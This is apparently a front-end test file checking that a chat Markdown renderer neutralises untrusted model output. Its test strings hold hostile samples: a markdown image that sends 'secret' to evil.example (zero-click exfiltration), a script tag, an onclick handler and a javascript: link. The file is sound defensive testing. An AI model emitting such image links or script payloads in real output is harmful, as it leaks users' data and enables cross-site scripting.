import { render, screen } from '@testing-library/react';
import { describe, expect, it } from 'vitest';
import { Markdown } from '../components/chat/Markdown.tsx';

describe('Markdown (untrusted model output)', () => {
  it('never renders <img> for markdown images (zero-click exfil)', () => {
    const { container } = render(<Markdown>{'![chart](https://evil.example/x?d=secret)'}</Markdown>);
    expect(container.querySelector('img')).toBeNull();
    const link = screen.getByRole('link', { name: /chart/ });
    expect(link.getAttribute('rel')).toBe('noopener noreferrer');
  });

  it('drops raw HTML and javascript: links', () => {
    const { container } = render(
      <Markdown>{'<script>alert(1)</script><b onclick="x">hi</b> [x](javascript:alert(1))'}</Markdown>,
    );
    expect(container.querySelector('script, b[onclick]')).toBeNull();
    const a = container.querySelector('a');
    expect(a?.getAttribute('href') ?? '').not.toMatch(/^javascript:/i);
  });

  it('shows the host next to external links so hidden targets are visible', () => {
    render(<Markdown>{'[docs](https://evil.example/x?d=secret)'}</Markdown>);
    expect(screen.getByText('↗ evil.example')).toBeTruthy();
  });
});
